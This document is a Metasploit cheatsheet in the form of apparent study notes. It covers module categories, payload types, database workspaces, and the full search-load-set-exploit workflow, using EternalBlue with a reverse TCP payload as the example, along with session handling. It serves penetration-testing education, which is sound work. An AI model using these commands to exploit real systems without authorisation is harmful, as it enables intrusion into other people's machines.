# Metasploit - Framework Cheatsheet

## What is Metasploit?

Metasploit is an exploitation framework that pairs vulnerabilities with working exploit code and payloads. Understanding three core concepts makes everything else click:

|Term|Analogy|Technical Meaning|
|---|---|---|
|**Vulnerability**|Broken lock on a door|A flaw in software that creates an opportunity for attack|
|**Exploit**|The act of opening the door|Code that triggers the vulnerability in a controlled way|
|**Payload**|What you do once inside|Code that runs on the target after the exploit succeeds|

An exploit without a payload triggers the flaw but produces nothing useful. A payload without an exploit has no way to reach the target. Metasploit pairs them.

---

## Module Categories

|Category|What It Does|
|---|---|
|`exploit`|Targets a specific vulnerability — largest category (~2,600 modules)|
|`auxiliary`|Everything that isn't direct exploitation: scanners, brute-forcers, fuzzers, fingerprinters|
|`payload`|Code that executes on the target after a successful exploit (~1,700 modules)|
|`post`|Runs after access is gained — hash dumping, pivoting, enumeration|
|`encoder`|Transforms payload data (removes bad characters) — **not** a reliable AV bypass|
|`nop`|Generates NOP sleds for buffer overflow padding — Metasploit handles this automatically|
|`evasion`|Purpose-built AV/EDR bypass techniques (~12 modules)|

---

## Payload Types

|Type|Naming|How It Works|
|---|---|---|
|**Single (Stageless)**|`shell_reverse_tcp` (underscore `_`)|Full payload in one package — larger but more reliable, no second download needed|
|**Stager**|`shell/reverse_tcp` (slash `/`)|Small first stage connects back, then downloads the full payload. Requires Metasploit handler.|
|**Stage**|—|The full payload downloaded by a stager|

> **Rule of thumb:** Catching with `nc`? Use stageless (underscore). Using `multi/handler`? Either works. If a staged payload isn't connecting, try stageless.

---

## Prompts — Know Where You Are

|Prompt|Context|What You Can Do|
|---|---|---|
|`root@machine~#`|Linux terminal|Standard Linux commands only|
|`msf6 >`|msfconsole, no module loaded|`search`, `use`, `sessions`, `setg`|
|`msf6 exploit(module/name) >`|Module loaded|`set`, `show options`, `exploit`, `check`, `back`|
|`meterpreter >`|Active Meterpreter session|Meterpreter commands — interacting with target|
|`C:\Windows\system32>`|OS shell on target|OS commands — executing on target machine|

> **Most common mistake:** Trying to run `set RHOSTS` from `msf6 >` with no module loaded, or running Linux commands inside a Meterpreter session. Always check your prompt.

---

## Database — Saving and Querying Results

Everything that touches the database in one place.

### Setup (once per Kali install)

```bash
sudo msfdb init                    # initialise the database
msfconsole
msf6 > db_status                   # confirm: "Connected to msf. Connection type: postgresql"
```

### Workspaces

```bash
workspace                          # list workspaces (* = active)
workspace -a <name>                # create new workspace and switch to it
workspace <name>                   # switch to existing workspace
workspace -d <name>                # delete workspace and all its data
```

### Saving Scan Results

```bash
# Option 1 — db_nmap: runs Nmap AND saves to DB in one command
db_nmap -sV -O <target>
db_nmap -sV -p- 10.10.10.0/24

# Option 2 — import an existing Nmap XML file
nmap -sV -oX scan.xml <target>        # run outside msfconsole with -oX
msf6 > db_import scan.xml             # import into active workspace

# Export DB contents (for reporting)
db_export -f xml /tmp/results.xml
```

> `db_nmap` accepts all standard Nmap flags. Use it instead of plain `nmap` whenever msfconsole is open — results are stored automatically with no extra steps.

### Querying Saved Results

```bash
hosts                              # all discovered hosts
hosts -S windows                   # filter hosts by OS keyword

services                           # all open ports and services
services -S smb                    # filter by service name
services -S http                   # filter by service name
services -p 445                    # filter by port number

vulns                              # vulnerabilities recorded by scanner modules
creds                              # credentials collected during the engagement
```

### Using Database Results as RHOSTS

Instead of typing IPs manually, pull them from the database:

```bash
hosts -R                           # set RHOSTS to ALL hosts in DB
services -R                        # set RHOSTS to ALL hosts with any service
services -S smb -R                 # set RHOSTS to hosts with SMB only
services -S ftp -R                 # set RHOSTS to hosts with FTP only
services -p 445 -R                 # set RHOSTS to hosts with port 445 open
```

### What Gets Saved Automatically

|Action|What Gets Stored|
|---|---|
|`db_nmap`|Hosts, ports, service names, versions, OS|
|`db_import`|Same as db_nmap|
|Running auxiliary scanner|Vulnerabilities → `vulns`|
|Successful brute force login|Credentials → `creds`|
|Successful exploit|Session info|

---

## Core Workflow

### 1. Launch

```bash
msfconsole
msfconsole -q          # quiet — skip the banner
```

### 2. Search for Modules

```bash
# Basic keyword search
search eternalblue
search apache 2.4.49

# Filtered search — most useful filters
search type:exploit platform:windows smb
search type:auxiliary name:smb
search cve:2017-0144
search type:exploit platform:linux http

# Exclude results
search type:exploit -platform:windows    # everything except Windows exploits

# Use numeric index from results instead of typing full path
use 0
info 0
```

**Search result columns:**

- `#` — numeric index, use instead of full path
- `Rank` — reliability rating (see below)
- `Check` — whether `check` command is supported (non-destructive test)

### 3. Inspect a Module

```bash
info exploit/windows/smb/ms17_010_eternalblue
info 0    # using index from search results
```

Key fields to check:

- **Privileged** — `Yes` = exploit lands as SYSTEM/root
- **Check supported** — `Yes` = you can verify vulnerability without exploiting
- **Available targets** — specific OS/version requirements

### 4. Load a Module

```bash
use exploit/windows/smb/ms17_010_eternalblue
use 0    # numeric index from search
```

Metasploit auto-selects a default payload on load. Prompt changes to show the loaded module.

### 5. Review and Set Options

```bash
show options        # see all required and optional parameters
show payloads       # list compatible payloads for this module
show targets        # list available target configurations
```

**Core parameters:**

|Parameter|Meaning|Notes|
|---|---|---|
|`RHOSTS`|Target IP(s)|Accepts single IP, CIDR, range, or `file:/path`|
|`RPORT`|Target port|Pre-populated with service default|
|`LHOST`|Your IP|Where target connects back to — always verify when on VPN|
|`LPORT`|Your listening port|Default 4444 — change if port is in use|
|`PAYLOAD`|Payload to deliver|Auto-selected, override with `set PAYLOAD`|
|`SESSION`|Session ID for post modules|Used with `post/` modules|

```bash
# Set options
set RHOSTS 10.10.10.5
set LHOST 10.10.14.1
set LPORT 4444
set PAYLOAD windows/x64/shell/reverse_tcp

# Verify everything before running
show options

# Clear a single option
unset RHOSTS

# Clear all options
unset all
```

### 6. Global vs Local Options

```bash
# set — local to current module only, lost when you switch modules
set RHOSTS 10.10.10.5

# setg — global, persists across all modules for the session
setg RHOSTS 10.10.10.5
setg LHOST 10.10.14.1

# Clear global
unsetg RHOSTS
```

> Use `setg` for values that stay constant (target IP, your IP). Use `set` for module-specific options (port, payload, session ID).

### 7. Check Before Exploiting

```bash
check    # verify target is vulnerable without sending exploit payload
```

Not all modules support this — see the `Check` column in search results. Use it when available, especially against sensitive targets.

### 8. Run

```bash
exploit        # launch the exploit
run            # alias for exploit — same thing
exploit -z     # exploit and immediately background the session on success
```

### 9. Navigate Back

```bash
back    # leave current module, return to msf6 > prompt
```

---

## Session Management

Sessions are active connections to compromised targets. Each gets a unique numeric ID.

|Session Type|Created By|Capabilities|
|---|---|---|
|Meterpreter|Meterpreter payload|Rich: file system, privesc, pivoting, post modules|
|Shell|shell payload|Basic OS command line (cmd.exe / /bin/sh)|
|Protocol|service-specific payloads|Targeted access to SMB, MySQL, MSSQL etc.|

```bash
# List all active sessions
sessions

# Interact with a session
sessions -i 1

# Background current session (return to msfconsole)
background        # or Ctrl+Z

# Name a session for tracking
sessions -n web_server -i 1

# Kill a specific session
sessions -k 1

# Kill ALL sessions (use carefully)
sessions -K
```

---

---

> Once you have a session, see [[11-CHEATSHEETS/metasploit_post]] for Meterpreter commands, privilege escalation, credential harvesting, and post modules.